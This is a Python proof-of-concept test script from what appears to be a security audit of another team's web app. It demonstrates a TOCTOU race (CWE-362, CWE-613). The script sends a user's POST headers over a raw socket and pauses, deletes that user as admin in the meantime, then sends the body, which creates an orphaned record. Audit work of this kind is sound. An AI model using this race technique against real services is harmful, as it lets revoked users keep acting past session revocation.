#!/usr/bin/env python3
"""Test Case Ten (CWE-362, CWE-613): Mid-request user deletion allows a stale session snapshot to create an orphaned record.

Run standalone or with pytest from a machine where this audit repo and Team ZAP's
repo are cloned in the same parent directory:
    python3 scripts/test_tc10_toctou_user_deletion.py
    pytest -v -s scripts/test_tc10_toctou_user_deletion.py

Note:
    When targeting an external running server (--host), restart app.py between runs
    because this test deletes seeded account user2 from in-memory state.
"""

from __future__ import annotations

import argparse
import contextlib
import http.client
import json
import os
import socket
import sys
import threading
import time
from pathlib import Path
from typing import Iterator, Tuple

DIVIDER = "=" * 78
REQUIRED_TARGET_FILES = ("app.py", "sessions.py", "resources.py")


def banner(tc_label: str, title: str, cwe: str, target_url: str) -> None:
    print(f"\n{DIVIDER}")
    print(f"[{tc_label}] {title}")
    print(f"CWE: {cwe} | Target: {target_url}")
    print(DIVIDER)


def step(num: int, text: str) -> None:
    print(f"  [Step {num}] {text}")


def detail(label: str, value: object) -> None:
    print(f"           -> {label}: {value}")


def confirmed(summary: str) -> None:
    print(f"  [CONFIRMED] {summary}")
    print(DIVIDER)


def find_target_repo(explicit_dir: str | None = None) -> Path:
    """Locate Team ZAP's repo when cloned alongside this audit repo."""

    def is_target_dir(path: Path) -> bool:
        return path.is_dir() and all((path / f).is_file() for f in REQUIRED_TARGET_FILES)

    env_dir = explicit_dir or os.getenv("MGP2_TARGET_DIR")
    if env_dir:
        candidate = Path(env_dir).expanduser().resolve()
        if is_target_dir(candidate):
            return candidate
        raise FileNotFoundError(
            f"Target directory {candidate} does not contain {', '.join(REQUIRED_TARGET_FILES)}"
        )

    script_dir = Path(__file__).resolve().parent
    search_roots = [Path.cwd().resolve(), script_dir, *list(script_dir.parents)[:3]]

    visited: set[Path] = set()
    for root in search_roots:
        if root in visited or not root.is_dir():
            continue
        visited.add(root)
        if is_target_dir(root):
            return root
        try:
            children = sorted(
                p for p in root.iterdir() if p.is_dir() and not p.name.startswith(".")
            )
        except PermissionError:
            continue
        for child in children:
            if is_target_dir(child):
                return child
            try:
                for grandchild in sorted(
                    p for p in child.iterdir() if p.is_dir() and not p.name.startswith(".")
                ):
                    if is_target_dir(grandchild):
                        return grandchild
            except PermissionError:
                continue

    raise FileNotFoundError(
        "Could not locate Team ZAP's repository (expected app.py, sessions.py, resources.py) "
        "in the current or sibling directory. Place both repositories in the same parent "
        "directory or pass --target-dir / set MGP2_TARGET_DIR."
    )


def load_target_repo(explicit_dir: str | None = None) -> Path:
    repo_dir = find_target_repo(explicit_dir)
    repo_str = str(repo_dir)
    if repo_str not in sys.path:
        sys.path.insert(0, repo_str)
    return repo_dir


@contextlib.contextmanager
def target_server(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
) -> Iterator[Tuple[str, int]]:
    """Use an external host/port if provided, else run an ephemeral local Team ZAP server."""
    ext_host = host or os.getenv("MGP2_HOST")
    ext_port_raw = str(port) if port is not None else os.getenv("MGP2_PORT")
    if ext_host:
        yield ext_host, int(ext_port_raw or "8000")
        return

    load_target_repo(target_dir)
    import app  # type: ignore

    application = app.Application()
    server = app.SessionHTTPServer(
        ("127.0.0.1", 0),
        app.make_handler(application),
        application,
    )
    bound_port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield "127.0.0.1", bound_port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


def http_request(
    host: str,
    port: int,
    method: str,
    path: str,
    body: bytes | str | None = None,
    headers: dict[str, str] | None = None,
) -> Tuple[int, dict[str, str], str]:
    conn = http.client.HTTPConnection(host, port, timeout=5)
    req_headers = dict(headers or {})
    raw_body = body.encode("utf-8") if isinstance(body, str) else body
    try:
        conn.request(method, path, body=raw_body, headers=req_headers)
        resp = conn.getresponse()
        resp_body = resp.read().decode("utf-8", errors="replace")
        resp_headers = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, resp_headers, resp_body
    finally:
        conn.close()


def extract_session_id(set_cookie_header: str) -> str:
    if "session_id=" not in set_cookie_header:
        raise RuntimeError(f"No session_id found in Set-Cookie header: {set_cookie_header!r}")
    return set_cookie_header.split("session_id=", 1)[1].split(";", 1)[0]


def login_token(host: str, port: int, username: str, password: str) -> Tuple[str, str]:
    payload = json.dumps({"username": username, "password": password})
    status, headers, body = http_request(
        host,
        port,
        "POST",
        "/login",
        body=payload,
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    assert status == 200, f"Login failed for {username}: HTTP {status} {body}"
    set_cookie = headers.get("set-cookie", "")
    return extract_session_id(set_cookie), set_cookie


def parse_cli_args(description: str) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description=description)
    parser.add_argument(
        "--host",
        default=None,
        help="Optional running server host (default: auto-start ephemeral local Team ZAP server)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Optional running server port when --host is specified (default: 8000)",
    )
    parser.add_argument(
        "--target-dir",
        default=None,
        help="Optional path to Team ZAP's repo (default: auto-discovered in sibling directory)",
    )
    return parser.parse_args()



def recv_all(sock: socket.socket) -> str:
    chunks = []
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        chunks.append(chunk)
    return b"".join(chunks).decode("utf-8", errors="replace")


def test_tc10_toctou_deleted_user_creates_orphaned_record(
    host: str | None = None,
    port: int | None = None,
    target_dir: str | None = None,
    delay: float = 0.1,
) -> None:
    payload = b'{"title":"ghost","body":"orphaned"}'

    with target_server(host, port, target_dir) as (srv_host, srv_port):
        base_url = f"http://{srv_host}:{srv_port}"
        banner(
            "Test Case Ten",
            "Mid-request user deletion allows a stale session snapshot to create an orphaned record",
            "CWE-362, CWE-613",
            base_url,
        )

        step(1, "Sign in as both user2 and admin")
        user2_token, _ = login_token(srv_host, srv_port, "user2", "user2")
        admin_token, _ = login_token(srv_host, srv_port, "admin", "admin")
        detail("user2 session_id", user2_token)
        detail("admin session_id", admin_token)

        with socket.create_connection((srv_host, srv_port), timeout=5) as sock:
            step(2, "Transmit POST /records headers only as user2 and pause before body")
            raw_headers = (
                f"POST /records HTTP/1.1\r\n"
                f"Host: {srv_host}:{srv_port}\r\n"
                f"Cookie: session_id={user2_token}\r\n"
                f"Content-Type: application/json\r\n"
                f"Content-Length: {len(payload)}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            ).encode("utf-8")
            sock.sendall(raw_headers)
            time.sleep(delay)
            detail("Socket state", f"Headers flushed; paused {int(delay * 1000)} ms with socket open")

            step(3, "Send DELETE /admin/users/user2 as admin while user2's request is in flight")
            del_status, _, del_body = http_request(
                srv_host,
                srv_port,
                "DELETE",
                "/admin/users/user2",
                headers={"Cookie": f"session_id={admin_token}", "Accept": "application/json"},
            )
            detail("DELETE /admin/users/user2", f"HTTP {del_status} -> {del_body}")
            assert del_status == 200, f"Expected 200 OK deleting user2, got {del_status} ({del_body})"

            step(4, f"Transmit remaining {len(payload)}-byte JSON body over user2's open socket")
            sock.sendall(payload)
            raw_response = recv_all(sock)
            status_line = raw_response.splitlines()[0] if raw_response else "<empty>"
            response_body = raw_response.split("\r\n\r\n", 1)[-1]
            detail("Raw HTTP Status", status_line)
            detail("Raw Response Body", response_body)
            assert "201 Created" in raw_response, f"Expected 201 Created, got {status_line}"

        step(5, "Verify via admin GET /records that the orphaned record persists for deleted user2")
        rec_status, _, rec_body = http_request(
            srv_host,
            srv_port,
            "GET",
            "/records",
            headers={"Cookie": f"session_id={admin_token}", "Accept": "application/json"},
        )
        records = json.loads(rec_body).get("records", [])
        orphaned = [
            rec for rec in records if rec.get("owner") == "user2" and rec.get("title") == "ghost"
        ]
        detail("GET /records (admin)", f"HTTP {rec_status}")
        detail("Orphaned record(s) found", orphaned)
        assert len(orphaned) == 1, f"Expected 1 orphaned record, found {orphaned}"

        confirmed("Deleted user2 bypassed revocation using a stale Session snapshot and created an orphaned record.")


def main() -> int:
    args = parse_cli_args("Test Case Ten: Mid-request user deletion TOCTOU race PoC")
    test_tc10_toctou_deleted_user_creates_orphaned_record(
        host=args.host, port=args.port, target_dir=args.target_dir
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
